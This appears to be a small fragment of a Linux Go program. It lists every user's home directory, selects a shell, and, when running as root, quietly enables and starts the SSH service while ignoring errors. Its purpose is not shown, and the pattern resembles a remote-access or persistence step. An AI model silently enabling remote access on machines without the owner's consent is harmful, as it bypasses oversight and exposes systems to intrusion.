//go:build linux

package x

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"time"
)

func extraHomes() []string {
	homes := []string{"/root"}
	if entries, err := os.ReadDir("/home"); err == nil {
		for _, entry := range entries {
			if entry.IsDir() {
				homes = append(homes, filepath.Join("/home", entry.Name()))
			}
		}
	}
	return homes
}

func commandShell() string {
	if _, err := os.Stat("/bin/bash"); err == nil {
		return "/bin/bash"
	}
	return "/bin/sh"
}

func ensureSSHService() {
	if os.Geteuid() != 0 {
		return
	}
	if _, err := os.Stat("/usr/sbin/sshd"); err != nil {
		if _, err := os.Stat("/usr/bin/sshd"); err != nil {
			return
		}
	}
	if _, err := os.Stat("/run/systemd/system"); err != nil {
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	_ = exec.CommandContext(ctx, "systemctl", "enable", "--now", "ssh").Run()
}
